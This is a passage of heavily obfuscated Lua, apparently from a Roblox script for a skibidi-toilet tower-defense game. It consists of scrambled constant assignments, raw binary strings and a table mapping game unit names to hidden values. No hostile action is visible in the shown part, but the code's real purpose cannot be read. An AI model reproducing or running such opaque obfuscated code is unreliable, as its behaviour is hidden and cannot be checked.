                hX[927], hX[949] = 26966977442061, 16816753434262;
                hX[793], hX[1003] = 7955, 15761948712107;
                hX[887], hX[795] = 32493215071002, 7964;
                hX[797] = 8164;
                hX[799] = 8186;
                hX[801] = 8385;
                hX[803] = 8445;
                hX[805] = 8584;
                hX[807] = 8628;
                hX[809] = 8720;
                hX[813] = 22715082795345;
                hX[811] = 8748;
                hX[813], hX[1116] = 8828, "\xb8\"\xebDo֧\xd7r\xe0X\x83\x86\xb2\x04b`\xd6'\xa5\x1c\xa4";
                hX[815] = 8875;
                hX[817] = 8888;
                hX[819] = 8901;
                hX[821] = 8902;
                hX[823] = 8923;
                hX[827] = 29294828139849;
                hX[825] = 8925;
                hX[829] = 18121678512374;
                hX[831] = 3963447052085;
                hX[829], hX[827] = 9209, 8975;
                hX[833] = 17233657356121;
                hX[831], hX[1019] = 9224, 12878463326061;
                hX[889], hX[833] = 25963902955322, 9256;
                hX[835] = 9483;
                hX[837] = 9670;
                hX[839] = 9763;
                hX[841] = 9831;
                hX[845] = 15907642301679;
                hX[843] = 10039;
                hX[1034], hX[1107] = "b\xee\x85\xe0\x10", 18420720836993;
                hX[845], hX[1122] = 10145, "[\xa6\xf8T\"\xd8\x1d5!Lw\x15\xd7";
                hX[849] = 14533884123759;
                hX[847] = 10322;
                hX[849], hX[1113] = 10370, 24621571878089;
                hX[851] = 10440;
                hX[853] = 10470;
                hX[857] = 25248191032813;
                hX[855] = 10472;
                hX[861] = 28603030205447;
                hX[859] = 10568;
                hX[857], hX[861] = 10560, 10712;
                hX[863] = 10837;
                hX[865] = 10841;
                hX[869] = 35014250299312;
                hX[867] = 10868;
                hX[869], hX[1085] = 10906, 8587404726174;
                hX[871] = 11265;
                hX[873] = 11283;
                hX[875] = 11365;
                hX[877] = 11365;
                hX[879] = 11401;
                hX[883] = 22174709737557;
                hX[881] = 11440;
                hX[1066], hX[883] = "dR\xbc\x99\x1a\xc3T\x9aW\x152z\xf0", 11516;
                hX[885] = 11674;
                hX[889] = 16285165772191;
                hX[887] = 11755;
                hX[889], hX[904] = 11764, "\xe1ѭ\x86vM\x10f\xadF\xbc\xb1\r\xd9\xf0=c\xd6\xcb'4\x86\x04 ";
                hX[891] = 11891;
                hX[895] = 33518823144696;
                hX[893] = 12176;
                hX[897] = 33386831527098;
                hX[897], hX[895] = 12540, 12431;
                hX[899] = 12593;
                hX[901] = 12614;
                hX[903] = 12631;
                hX[907] = 7710164585990;
                hX[905] = 12768;
                hX[909] = 16802340200080;
                hX[907], hX[909] = 12985, 13140;
                hX[911] = 13184;
                hX[913] = 13437;
                hX[915] = 13457;
                hX[917] = 13715;
                hX[919] = 13771;
                hX[921] = 14151;
                hX[923] = 14373;
                hX[925] = 14475;
                hX[927] = 15018;
                hX[929] = 15172;
                hX[931] = 15426;
                hX[933] = 15497;
                hX[935] = 15776;
                hX[937] = 15786;
                hX[939] = 15918;
                hX[941] = 15945;
                hX[943] = 16196;
                hX[945] = 16328;
                hX[947] = 17085;
                hX[949] = 17237;
                hX[951] = 17249;
                hX[953] = 17436;
                hX[955] = 17597;
                hX[957] = 17739;
                hX[959] = 17753;
                hX[961] = 17814;
                hX[963] = 17828;
                hX[965] = 17923;
                hX[967] = 18124;
                hX[969] = 18159;
                hX[973] = 20981866358314;
                hX[971] = 18233;
                hX[1096], hX[1079], hX[973] = "X\xfb\xff\xa3\x9e2\xa0\x81\x1d\x93\xc3b-\xd4\xf0\n", 17466611720133, 18236;
                hX[975] = 18726;
                hX[977] = 18856;
                hX[979] = 18878;
                hX[981] = 18967;
                hX[983] = 19002;
                hX[985] = 19249;
                hX[987] = 19292;
                hX[989] = 19316;
                hX[993] = 27116098777426;
                hX[991] = 19319;
                hX[995] = 31215469885639;
                hX[993], hX[1054], hX[995], hX[1103] = 19648, "\xfcݐ\xe0W\x94\x80E\x12\r\xed(@", 19870, 35112944123870;
                hX[997] = 19916;
                hX[999] = 19967;
                hX[1001] = 19995;
                hX[1003] = 20200;
                hX[1005] = 20617;
                hX[1007] = 21883;
                hX[1009] = 22004;
                hX[1011] = 22214;
                hX[1013] = 22264;
                hX[1015] = 22382;
                hX[1093], hX[1055] = 1221473157688, 8006270160528;
                hX[1017] = 22719;
                hX[1019] = 22776;
                hX[1021] = 22977;
                hX[1023] = 23023;
                hX[1025] = 23091;
                hX[1027] = 23095;
                hX[1029] = 23448;
                hX[1031] = 23565;
                hX[1033] = 24057;
                hX[1035] = 24133;
                hX[1037] = 24220;
                hX[1039] = 24311;
                hX[1041] = 25135;
                hX[1043] = 25428;
                hX[1045] = 25473;
                hX[1049] = 6200851024711;
                hX[1047] = 25609;
                hX[1051] = 4456777762843;
                hX[1051], hX[1049] = 25890, 25700;
                hX[1055] = 33316949802138;
                hX[1053] = 26315;
                hX[1055], hX[1099] = 26491, 26507296485431;
                hX[1057] = 26492;
                hX[1059] = 26674;
                hX[1061] = 26942;
                hX[1063] = 27120;
                hX[1065] = 27142;
                hX[1067] = 27200;
                hX[1069] = 27504;
                hX[1071] = 27964;
                hX[1075] = 13853708966195;
                hX[1073] = 28172;
                hX[1077] = 17466611720133;
                hX[1077], hX[1075] = 28371, 28223;
                hX[1079] = 28374;
                hX[1081] = 28388;
                hX[1083] = 28474;
                hX[1085] = 29878;
                hX[1087] = 30009;
                hX[1089] = 30234;
                hX[1091] = 30910;
                hX[1093] = 31062;
                hX[1095] = 31066;
                hX[1097] = 31413;
                hX[1101] = 35112944123870;
                hX[1099] = 31496;
                hX[1101], hX[1106] = 31619, "Pڍ\x9a\x9d\xffi}\x17\x15)c\xe5d\x12\xe8\x10\xf0Q\x12\xb8i";
                hX[1103] = 31725;
                hX[1105] = 31947;
                hX[1107] = 32019;
                hX[1109] = 32292;
                hX[1111] = 32746;
                hX[1115] = 32865;
                hX[1113] = 32856;
                hX[1117] = 33118;
                hX[1119] = 33162;
                hX[1121] = 34413;
                hX[1123] = 35405;
                hX[1125] = 35411;
                hX[1127] = 36821;
                hX[1129] = 36940;
                hX[1131] = 38036;
                hX[1133] = 38419;
                hX[1135] = 38595;
                hX[1139] = 28477199070156;
                hX[1137] = 38647;
                hX[1141] = 6652084505625;
                hX[1139], hX[1141] = 38979, 39273;
                hX[1143] = 39969;
                r34 = {
                    ["JetpackCameraman-Shiny"] = 1,
                    ["TitanBunnyCameraman-Shiny"] = 1,
                    ["LeprechaunCameraman-Shiny"] = 1,
                    ["AstroUpgradedTitanCameraman-Shiny"] = 1,
                    ["SaberMutantToilet-Shiny"] = 1,
                    ["TitanCactusMan-Shiny"] = 1,
                    ["EngineerCameraman-Shiny"] = 1,
                    ["HealerTVWoman-Shiny"] = 1,
                    ["ToiletMan-Shiny"] = 1,
                    ["TitanSandMan-Shiny"] = 1,
                    ["AquatitanSpeakerman-Shiny"] = 1,
                    ["TitanSigmaMan-Shiny"] = 1,
                    ["TitanPresentMan-Shiny"] = 1,
                    ["Clockwoman-Shiny"] = 1,
                    ["TitanBeachBallMan-Shiny"] = 1,
                    ["SinisterTitanTVMan-Shiny"] = 1,
                    ["LargeFireworkCameraman-Shiny"] = 1,
                    ["TitanColosseusMaximus-Shiny"] = 1,
                    ["TitanCameraman-Shiny"] = 1,
                    ["MicrowaveMan-Shiny"] = 1,
                    ["MewingTVMan-Shiny"] = 1,
                    ["CorruptedCameraman-Shiny"] = 1,
                    ["DementedTitanCameraman-Shiny"] = 1,
                    ["DualBladeBunnyman-Shiny"] = 1,
                    ["\x05\x14\xc7\x008\x7f \xc8?\xf7\x1fp\x1d\xbd\x14\xec1"] = 1,
                    ["\x05\x14\xc7\x008\x7f \xc8?\xf7\x1fp\x1d\xbd\x14\xec1"] = 1,
                    [hX[1][hX[3]]] = hX[1],
                    ["OhioCameraman-Shiny"] = hX[3],
                    ["TVWoman-Shiny"] = hX[5],
                    ["LargeScientistCameraman-Shiny"] = hX[7],
                    ["FrostDJSpeakerman-Shiny"] = hX[9],
                    ["DJTVMan-Shiny"] = hX[11],
                    ["TitanPencilWoman-Shiny"] = hX[13],
                    ["TitanFireworkMan-Shiny"] = hX[15],
                    ["SpiderTV-Shiny"] = hX[17],
                    ["Speakerman-Shiny"] = hX[19],
                    ["UpgradedTitanClockman-Shiny"] = hX[21],
                    ["PumpkinFarmer-Shiny"] = hX[23],
                    ["LargeTurkeySpeakerman-Shiny"] = hX[25],
                    ["HackedJuggernautTitan-Shiny"] = hX[27],
                    ["GoldenFutureLargeClockman-Shiny"] = hX[29],
                    ["ChiefDrillman-Shiny"] = hX[31],
                    ["CageScientistClockman-Shiny"] = hX[33],
                    ["GammaRaySniper-Shiny"] = hX[35],
                    ["GoldenTitanSpeakerman-Shiny"] = hX[37],
                    ["MechBunnyTitan-Shiny"] = hX[39],
                    ["LargeClockman-Shiny"] = hX[41],
                    ["ScientistCameraman-Shiny"] = hX[43],
                    ["ChronoClockman-Shiny"] = hX[45],
                    ["OwnerCameraman-Shiny"] = hX[47],
                    ["VolcanicTitan-Shiny"] = hX[49],
                    ["TitanMeatballMan-Shiny"] = hX[51],
                    ["TitanClockmaker-Shiny"] = hX[53],
                    ["TurkeyCameraman-Shiny"] = hX[55],
                    ["TitanBoomboxMan-Shiny"] = hX[57],
                    ["TitanGrillTVMan-Shiny"] = hX[59],
                    ["CupidCamerawoman-Shiny"] = hX[61],
                    ["TitanFreedomSpeakerman-Shiny"] = hX[63],
                    ["Jeffrey-Shiny"] = hX[65],
                    ["HyperUpgradedTitanSpeakerman-Shiny"] = hX[67],
                    ["TitanInfectedSpeakerman-Shiny"] = hX[69],
                    ["TitanFanman-Shiny"] = hX[71],
                    ["Telanthric-Shiny"] = hX[73],
                    ["CameraSpider-Shiny"] = hX[75],
                    ["MonsterSpeakerman-Shiny"] = hX[77],
                    ["ScarySpeakerman-Shiny"] = hX[79],
                    ["ManFaceMan-Shiny"] = hX[81],
                    ["NutcrackerCameraman-Shiny"] = hX[83],
                    ["TurkeySpeakerman-Shiny"] = hX[85],
                    ["StockingSpeakerman-Shiny"] = hX[87],
                    ["CarnivalBassBlasterSpeakerman-Shiny"] = hX[89],
                    ["FuturisticTitanSpeakerman-Shiny"] = hX[91],
                    ["CorruptBombardiroCrocodilo-Shiny"] = hX[93],
                    ["TitanCryoClockStriker-Shiny"] = hX[95],
                    ["SigmaDrillman-Shiny"] = hX[97],
                    ["Backman-Shiny"] = hX[99],
                    ["CloneTitanTVMan-Shiny"] = hX[101],
                    ["UpgradedTitanDrilldragon-Shiny"] = hX[103],
                    ["TitanKrampus-Shiny"] = hX[105],
                    ["SwatToilet-Shiny"] = hX[107],
                    ["EggLauncherCameraman-Shiny"] = hX[109],
                    ["DisasterScientistMech-Shiny"] = hX[111],
                    ["SantaTVMan-Shiny"] = hX[113],
                    ["CreatorPencilman-Shiny"] = hX[115],
                    ["TitanDiceMan-Shiny"] = hX[117],
                    ["Drillwoman-Shiny"] = hX[119],
                    ["ZombieHordeCameraman-Shiny"] = hX[121],
                    ["RingmasterCameraman-Shiny"] = hX[123],
                    ["ChristmasTreeMan-Shiny"] = hX[125],
                    ["RobotCameraman-Shiny"] = hX[127],
                    ["TorchTVMan-Shiny"] = hX[129],
                    ["TitanTurkeyMan-Shiny"] = hX[131],
                    ["SpeakerSpider-Shiny"] = hX[133],
                    ["TitanAdminCameraman-Shiny"] = hX[135],
                    ["TitanMafiaToilet-Shiny"] = hX[137],
                    ["ElectricTVMan-Shiny"] = hX[139],
                    ["WitchCamerawoman-Shiny"] = hX[141],
                    ["RAMTVMan-Shiny"] = hX[143],
                    ["Chair-Shiny"] = hX[145],
                    ["SpeakerwomansRoseFarm-Shiny"] = hX[147],
                    ["TitanBucketHeadSpeakerWoman-Shiny"] = hX[149],
                    ["VampireCameraman-Shiny"] = hX[151],
                    ["BrutusTheBound-Shiny"] = hX[153],
                    ["TitanMicrophoneMan-Shiny"] = hX[155],
                    ["TitanReaperTVMan-Shiny"] = hX[157],
                    ["WreathCamerawoman-Shiny"] = hX[159],
                    ["FuturisticTitanCameraman-Shiny"] = hX[161],
                    ["LargeHeartSpeakerman-Shiny"] = hX[163],
                    ["TitanTrapMan-Shiny"] = hX[165],
                    ["NukeTVMan-Shiny"] = hX[167],
                    ["ChronoSkull-Shiny"] = hX[169],
                    ["TitanDoomspeaker-Shiny"] = hX[171],
                    ["ScientistSpeakerman-Shiny"] = hX[173],
                    ["DualBladeSamuraiCameraman-Shiny"] = hX[175],
                    ["AnnouncerCameraman-Shiny"] = hX[177],
                    ["ElfCamerawoman-Shiny"] = hX[179],
                    ["ReindeerSpeakerman-Shiny"] = hX[181],
                    ["Lucky3DPrinterman-Shiny"] = hX[183],
                    ["InfectedToilet-Shiny"] = hX[185],
                    ["GravityGunCameraman-Shiny"] = hX[187],
                    ["ToxicUpgradedTitanCameraman-Shiny"] = hX[189],
                    ["MaceCameraman-Shiny"] = hX[191],
                    ["TitanOctopusMan-Shiny"] = hX[193],
                    ["TitanReaperCameraman-Shiny"] = hX[195],
                    ["TitanMogman-Shiny"] = hX[197],
                    ["TitanEggreaper-Shiny"] = hX[199],
                    ["TitanSamuraiCameraman-Shiny"] = hX[201],
                    ["SpeakerDrillPencilClockTVCameraman-Shiny"] = hX[203],
                    ["DiceCameraman-Shiny"] = hX[205],
                    ["StaticSpeakerman-Shiny"] = hX[207],
                    ["ShieldCameraman-Shiny"] = hX[209],
                    ["TitanSpeakerman3"] = hX[211],
                    ["CyberTitanCameraman-Shiny"] = hX[213],
                    ["HamburgerTVMan-Shiny"] = hX[215],
                    ["BombardiroCrocodilo-Shiny"] = hX[217],
                    ["TitanSamuraiSpeakerwoman-Shiny"] = hX[219],
                    ["TitanClockmaker"] = hX[221],
                    ["TitanAngelicCameraman-Shiny"] = hX[223],
                    ["TitanPilgrimCameraman-Shiny"] = hX[225],
                    ["UpgradedScientistClockman-Shiny"] = hX[227],
                    ["CloneTitanCameraman-Shiny"] = hX[229],
                    ["FutureLargeClockman-Shiny"] = hX[231],
                    ["SamuraiCameraman-Shiny"] = hX[233],
                    ["TitanLeviathanSpeakerman-Shiny"] = hX[235],
                    ["DJSpeakerman-Shiny"] = hX[237],
                    ["UpgradedStriderToilet-Shiny"] = hX[239],
                    ["HotDogSpeakerman-Shiny"] = hX[241],
                    ["LargeFanman-Shiny"] = hX[243],
                    ["CandyLauncherSpeakerman-Shiny"] = hX[245],
                    ["CameraMothership-Shiny"] = hX[247],
                    ["TitanKrakenSpeakerman-Shiny"] = hX[249],
                    ["TitanTitanMan-Shiny"] = hX[251],
                    ["SawUpgradedTitanCameraman-Shiny"] = hX[253],
                    ["MutantToiletUnit-Shiny"] = hX[255],
                    ["KingpinTitanCameraman-Shiny"] = hX[257],
                    ["CoconutCameraman-Shiny"] = hX[259],
                    ["GiraffaMeloniera-Shiny"] = hX[261],
                    ["FireworkCameraman-Shiny"] = hX[263],
                    ["NorthernTitanClockman-Shiny"] = hX[265],
                    ["DrillHelicopter-Shiny"] = hX[267],
                    ["PrinterHenchman-Shiny"] = hX[269],
                    ["POVCameraman-Shiny"] = hX[271],
                    ["ScientistCameraman1337-Shiny"] = hX[273],
                    ["KingDrillman-Shiny"] = hX[275],
                    ["TitanGardeningCameraman-Shiny"] = hX[277],
                    ["Fanman-Shiny"] = hX[279],
                    ["ZombieTitanTVMan-Shiny"] = hX[281],
                    ["PencilMech-Shiny"] = hX[283],
                    ["ArmoredDrillman-Shiny"] = hX[285],
                    ["GrimReaperman-Shiny"] = hX[287],
                    ["LargeBunnyman-Shiny"] = hX[289],
                    ["TitanYetiTVMan-Shiny"] = hX[291],
                    ["TurkeyHerderSpeakerman-Shiny"] = hX[293],
                    ["ScientistDrillman-Shiny"] = hX[295],
                    ["BrrBrrPatapim-Shiny"] = hX[297],
                    ["TitanChimneyMan-Shiny"] = hX[299],
                    ["EvilTvMan-Shiny"] = hX[301],
                    ["FallenClockman-Shiny"] = hX[303],
                    ["TitanForcefieldMan-Shiny"] = hX[305],
                    ["BossToiletUnit-Shiny"] = hX[307],
                    ["HunterAstroMutant-Shiny"] = hX[309],
                    ["CorruptedTitanClockMan-Shiny"] = hX[311],
                    ["OctopusVIP-Shiny"] = hX[313],
                    ["OmegaReactorOverlord-Shiny"] = hX[315],
                    ["TitanSantaCameraman-Shiny"] = hX[317],
                    ["BuffMutantToilet-Shiny"] = hX[319],
                    ["AlarmClockman-Shiny"] = hX[321],
                    ["ClockClockman-Shiny"] = hX[323],
                    ["UpgradedMechCameraman-Shiny"] = hX[325],
                    ["SmoothToilet-Shiny"] = hX[327],
                    ["GlitchCameraman-Shiny"] = hX[329],
                    ["TitanCH4DCameraman-Shiny"] = hX[331],
                    ["MilitaryMutantToiletGirl-Shiny"] = hX[333],
                    ["UpgradedCamerawoman-Shiny"] = hX[335],
                    ["TitanCinnamonman-Shiny"] = hX[337],
                    ["UpgradedTitanSpeakerman-Shiny"] = hX[339],
                    ["SeagullCameraman-Shiny"] = hX[341],
                    ["ShadowTVMan-Shiny"] = hX[343],
                    ["ProcessorCameraman-Shiny"] = hX[345],
                    ["AstroGunCameraman-Shiny"] = hX[347],
                    ["RedLaserCameraman-Shiny"] = hX[349],
                    ["TitanCinemaman-Shiny"] = hX[351],
                    ["MaceCamerawoman-Shiny"] = hX[353],
                    ["RainbowFutureLargeClockman-Shiny"] = hX[355],
                    ["ArachnidMilitantToilet-Shiny"] = hX[357],
                    ["Larry-Shiny"] = hX[359],
                    ["SniperCameraman-Shiny"] = hX[361],
                    ["UpgradedTitanCinemaman-Shiny"] = hX[363],
                    ["KatanaSpeakerwoman-Shiny"] = hX[365],
                    ["OracleSpeakerman-Shiny"] = hX[367],
                    ["GingerbreadHouse-Shiny"] = hX[369],
                    ["LargePrinterMan-Shiny"] = hX[371],
                    ["LuckySpeakerman-Shiny"] = hX[373],
                    ["AmplifierMicrophoneMan-Shiny"] = hX[375],
                    ["EternalClockTitan-Shiny"] = hX[377],
                    ["ShotgunCameraman-Shiny"] = hX[379],
                    ["LargeLaserCameraman-Shiny"] = hX[381],
                    ["TitanAlienMan-Shiny"] = hX[383],
                    ["CornFarmer-Shiny"] = hX[385],
                    ["BossToilet5-Shiny"] = hX[387],
                    ["AssassinDrillman-Shiny"] = hX[389],
                    ["AmericanSpeakerman-Shiny"] = hX[391],
                    ["TitanReaperSpeakerman-Shiny"] = hX[393],
                    ["UpgradedTitanCameraman-Shiny"] = hX[395],
                    ["OwnerCameraman"] = hX[397],
                    ["TitanSpeakerStrider-Shiny"] = hX[399],
                    ["TitanForcefieldWoman-Shiny"] = hX[401],
                    ["IceCreamSpeakerman-Shiny"] = hX[403],
                    ["SwordClockman-Shiny"] = hX[405],
                    ["KnifeUpgradedTitanSpeakerman-Shiny"] = hX[407],
                    ["TitanFreedomSpeakerman"] = hX[409],
                    ["TitanSwatCameraman-Shiny"] = hX[411],
                    ["TitanSantaTVMan-Shiny"] = hX[413],
                    ["TitanGrillTVMan"] = hX[415],
                    ["TheGoldenSkibidi-Shiny"] = hX[417],
                    ["Jeffrey"] = hX[419],
                    ["OctopusTVMan-Shiny"] = hX[421],
                    ["TitanHeartMan-Shiny"] = hX[423],
                    ["ChickenstormDrillman-Shiny"] = hX[425],
                    ["WastelandEnforcer-Shiny"] = hX[427],
                    ["BombClockman-Shiny"] = hX[429],
                    ["CameraDropship-Shiny"] = hX[431],
                    ["EmperorCameraman-Shiny"] = hX[433],
                    ["CopCameraman-Shiny"] = hX[435],
                    ["PineappleSpeakerman-Shiny"] = hX[437],
                    ["GunPencilman-Shiny"] = hX[439],
                    ["EasterSpeakerman-Shiny"] = hX[441],
                    ["TitanCenturionSpeakerman-Shiny"] = hX[443],
                    ["TitanCryoClockStriker"] = hX[445],
                    ["HeadlessSpeakerman-Shiny"] = hX[447],
                    ["SergeantDrillman-Shiny"] = hX[449],
                    ["LoveBladeCameraman-Shiny"] = hX[451],
                    ["TitanOrcaSpeakerman-Shiny"] = hX[453],
                    ["CappuccinoAssassino-Shiny"] = hX[455],
                    ["Pencilman-Shiny"] = hX[457],
                    ["ChristmasLightsSpeakerman-Shiny"] = hX[459],
                    ["AirplaneToiletUnit-Shiny"] = hX[461],
                    ["TitanBasketman-Shiny"] = hX[463],
                    ["CameraTurkey-Shiny"] = hX[465],
                    ["TitanLuckbringerDrillman-Shiny"] = hX[467],
                    ["iamEvan-Shiny"] = hX[469],
                    ["MobBossToilet-Shiny"] = hX[471],
                    ["SnowglobeTVMan-Shiny"] = hX[473],
                    ["StockingSpeakerman"] = hX[475],
                    ["StriderToiletUnit-Shiny"] = hX[477],
                    ["CuckooClockman-Shiny"] = hX[479],
                    ["SkibidiClaus-Shiny"] = hX[481],
                    ["ChiefDrillman"] = hX[483],
                    ["JuggernautTitanTVMan-Shiny"] = hX[485],
                    ["TitanSharkSpeakerman-Shiny"] = hX[487],
                    ["CorruptBombardiroCrocodilo"] = hX[489],
                    ["FuturisticScientist-Shiny"] = hX[491],
                    ["PendulumClockman-Shiny"] = hX[493],
                    ["ManFaceMan"] = hX[495],
                    ["VeryImportantTitan-Shiny"] = hX[497],
                    ["OctopusCameraman-Shiny"] = hX[499],
                    ["GreenLaserCameraman-Shiny"] = hX[501],
                    ["ShellSpeakerman-Shiny"] = hX[503],
                    ["TitanMotherboard-Shiny"] = hX[505],
                    ["NutcrackerCameraman"] = hX[507],
                    ["DarkDrillman-Shiny"] = hX[509],
                    ["SpeakerVan-Shiny"] = hX[511],
                    ["MageCameraman-Shiny"] = hX[513],
                    ["BaldToilet-Shiny"] = hX[515],
                    ["Backman"] = hX[517],
                    ["LargeForcefieldCameraman-Shiny"] = hX[519],
                    ["TitanFastArmoredCameraman-Shiny"] = hX[521],
                    ["CloneTitanTVMan"] = hX[523],
                    ["TurkeyClockman-Shiny"] = hX[525],
                    ["CloneTitanSpeakerman-Shiny"] = hX[527],
                    ["SwatToilet"] = hX[529],
                    ["FrostTitanSpeakerman"] = hX[531],
                    ["FrozenSpeakerman-Shiny"] = hX[533],
                    ["CarnivalBassBlasterSpeakerman"] = hX[535],
                    ["MysticalTitan-Shiny"] = hX[537],
                    ["BladestormBrute-Shiny"] = hX[539],
                    ["BurgalarTVMan-Shiny"] = hX[541],
                    ["TitanCameraStrider-Shiny"] = hX[543],
                    ["InfluencerCameraman-Shiny"] = hX[545],
                    ["DarkPrinterMan-Shiny"] = hX[547],
                    ["KneeSurgeryClockman-Shiny"] = hX[549],
                    ["TitanParadoxDrillman-Shiny"] = hX[551],
                    ["TitanMeatballMan"] = hX[553],
                    ["PrinterMan-Shiny"] = hX[555],
                    ["LuckyCameraman-Shiny"] = hX[557],
                    ["CrabCameraman-Shiny"] = hX[559],
                    ["AxeUpgradedTitanSpeakerman-Shiny"] = hX[561],
                    ["ChristmasTreeMan"] = hX[563],
                    ["BonecaAmbalabu-Shiny"] = hX[565],
                    ["RobotCameraman"] = hX[567],
                    ["TrapMan-Shiny"] = hX[569],
                    ["BassMicrophoneMan-Shiny"] = hX[571],
                    ["TitanKrampus"] = hX[573],
                    ["Drillman-Shiny"] = hX[575],
                    ["GalaxyTungTung"] = hX[577],
                    ["ShieldMicrophoneMan-Shiny"] = hX[579],
                    ["DetectiveCameraman-Shiny"] = hX[581],
                    ["QTX6700Speakerman-Shiny"] = hX[583],
                    ["RamenChefTVMan-Shiny"] = hX[585],
                    ["DisasterScientistMech"] = hX[587],
                    ["MafiaToiletUnit-Shiny"] = hX[589],
                    ["KaijuTitanSpeakerman-Shiny"] = hX[591],
                    ["CrossSpeakerwoman-Shiny"] = hX[593],
                    ["SparklerCameraman-Shiny"] = hX[595],
                    ["HazmatOperator-Shiny"] = hX[597],
                    ["TitanTurkeyMan"] = hX[599],
                    ["TitanRainbowClockman-Shiny"] = hX[601],
                    ["GalaxyTungTung-Shiny"] = hX[603],
                    ["DarkBlueSuitCameraman-Shiny"] = hX[605],
                    ["KrampusCameraman-Shiny"] = hX[607],
                    ["LayeredDrillman-Shiny"] = hX[609],
                    ["MicrophoneMan-Shiny"] = hX[611],
                    ["HotCocoaSpeakerwoman-Shiny"] = hX[613],
                    ["Pool-Shiny"] = hX[615],
                    ["ChillClockGuy-Shiny"] = hX[617],
                    ["TitanMafiaToilet"] = hX[619],
                    ["AquatitanSpeakerman"] = hX[621],
                    ["CamoToiletUnit-Shiny"] = hX[623],
                    ["RobberCameraman-Shiny"] = hX[625],
                    ["TitanDiceMan"] = hX[627],
                    ["ElectricTVMan"] = hX[629],
                    ["TitanSnowman-Shiny"] = hX[631],
                    ["TrickorTreatCameraman-Shiny"] = hX[633],
                    ["RingmasterCameraman"] = hX[635],
                    ["FuturisticTitanTVMan-Shiny"] = hX[637],
                    ["PuppetMasterTVMan"] = hX[639],
                    ["BarbarianLargeTVMan-Shiny"] = hX[641],
                    ["ForcefieldCameraman-Shiny"] = hX[643],
                    ["ShogunCameraman-Shiny"] = hX[645],
                    ["MafiaMutant-Shiny"] = hX[647],
                    ["ToyClockman-Shiny"] = hX[649],
                    ["LaserPlungerwoman-Shiny"] = hX[651],
                    ["BombombiniGusini-Shiny"] = hX[653],
                    ["SandshieldSoldier-Shiny"] = hX[655],
                    ["UpgradedTitanDrillMan-Shiny"] = hX[657],
                    ["TitanAdminCameraman"] = hX[659],
                    ["UpgradedRefinedDrillman-Shiny"] = hX[661],
                    ["CameraCornucopia-Shiny"] = hX[663],
                    ["HeartbrokenTVMan-Shiny"] = hX[665],
                    ["ToiletUnit-Shiny"] = hX[667],
                    ["FutureCameraman-Shiny"] = hX[669],
                    ["ChimpanziniBananini-Shiny"] = hX[671],
                    ["SkeletonCameraman-Shiny"] = hX[673],
                    ["GammaRaySniper"] = hX[675],
                    ["CheeseDrillman-Shiny"] = hX[677],
                    ["TitanMicrophoneMan"] = hX[679],
                    ["RAMTVMan"] = hX[681],
                    ["TitanBucketHeadSpeakerWoman"] = hX[683],
                    ["TitanShiverguardClockman-Shiny"] = hX[685],
                    ["ForcefieldSpeakerman-Shiny"] = hX[687],
                    ["AlphaSpeakerman-Shiny"] = hX[689],
                    ["SamuraiSpeakerman-Shiny"] = hX[691],
                    ["SolarFlareTVMan"] = hX[693],
                    ["RefinedDrillman-Shiny"] = hX[695],
                    ["LowFlowTVMan-Shiny"] = hX[697],
                    ["TitanTrapMan"] = hX[699],
                    ["AngelicGuardian"] = hX[701],
                    ["TitanReaperTVMan"] = hX[703],
                    ["LaserGunCameraman-Shiny"] = hX[705],
                    ["MinigunCamerawoman-Shiny"] = hX[707],
                    ["SpearSpeakerman-Shiny"] = hX[709],
                    ["DualBatSpeakerman-Shiny"] = hX[711],
                    ["TitanAbomination"] = hX[713],
                    ["ExecutionerTitanSpeakerman"] = hX[715],
                    ["ComputerSpeakerman-Shiny"] = hX[717],
                    ["LaserCameramanCar-Shiny"] = hX[719],
                    ["MechCameraman-Shiny"] = hX[721],
                    ["BrutusTheBound"] = hX[723],
                    ["FuturisticTitanCameraman"] = hX[725],
                    ["SpeakerLargeTVMan-Shiny"] = hX[727],
                    ["HammerPencilman"] = hX[729],
                    ["CameramanCar-Shiny"] = hX[731],
                    ["DancingSpeakerwoman-Shiny"] = hX[733],
                    ["TitanPencilWoman"] = hX[735],
                    ["SummerJuggernaut-Shiny"] = hX[737],
                    ["SecretAgent-Shiny"] = hX[739],
                    ["Telanthric"] = hX[741],
                    ["TitanBoomboxMan"] = hX[743],
                    ["JetpackSpeakerman-Shiny"] = hX[745],
                    ["DarkSpeakerman-Shiny"] = hX[747],
                    ["PuppetMasterTVMan-Shiny"] = hX[749],
                    ["TitanInfectedSpeakerman"] = hX[751],
                    ["CageScientistClockman"] = hX[753],
                    ["ScarecrowCameraman-Shiny"] = hX[755],
                    ["TitanPlungerCameraman"] = hX[757],
                    ["TurkeyDrillman-Shiny"] = hX[759],
                    ["MafiaBossCameraman-Shiny"] = hX[761],
                    ["NinjaCameraman-Shiny"] = hX[763],
                    ["SummerJuggernaut"] = hX[765],
                    ["InfectedFutureClockman-Shiny"] = hX[767],
                    ["TitanTVMan-Shiny"] = hX[769],
                    ["TitanGlacierTVMan-Shiny"] = hX[771],
                    ["TitanWatchmanOfDoom-Shiny"] = hX[773],
                    ["DJToilet-Shiny"] = hX[775],
                    ["TitanSpeakerman-Shiny"] = hX[777],
                    ["TitanDoomspeaker"] = hX[779],
                    ["ChronoClockman"] = hX[781],
                    ["DualBladeSamuraiCameraman"] = hX[783],
                    ["TitanFireworkMan"] = hX[785],
                    ["BuzzsawSkibidiMutant-Shiny"] = hX[787],
                    ["Lucky3DPrinterman"] = hX[789],
                    ["PlasmaTitanCameraman-Shiny"] = hX[791],
                    ["WreathCamerawoman"] = hX[793],
                    ["IrradiatedCameraman-Shiny"] = hX[795],
                    ["TitanCactusMan"] = hX[797],
                    ["ShrimpSpeakerman-Shiny"] = hX[799],
                    ["SamuraiTVMan-Shiny"] = hX[801],
                    ["ExecutionerTitanSpeakerman-Shiny"] = hX[803],
                    ["ChronoSkull"] = hX[805],
                    ["TitanAbomination-Shiny"] = hX[807],
                    ["InfectedToilet"] = hX[809],
                    ["TitanSamuraiCameraman"] = hX[811],
                    ["PotOGoldCameraman-Shiny"] = hX[813],
                    ["TitanPlungerCameraman-Shiny"] = hX[815],
                    ["QuantumCameraman"] = hX[817],
                    ["BalloonPopTVMan-Shiny"] = hX[819],
                    ["Tralala-Shiny"] = hX[821],
                    ["ChainedWatchmanOfDoom"] = hX[823],
                    ["OmegaReactorOverlord"] = hX[825],
                    ["TitanGlacierTVMan"] = hX[827],
                    ["TurkeyTVMan-Shiny"] = hX[829],
                    ["AngelicGuardian-Shiny"] = hX[831],
                    ["TitanColosseusMaximus"] = hX[833],
                    ["SnowboardCameraman-Shiny"] = hX[835],
                    ["TitanOctopusMan"] = hX[837],
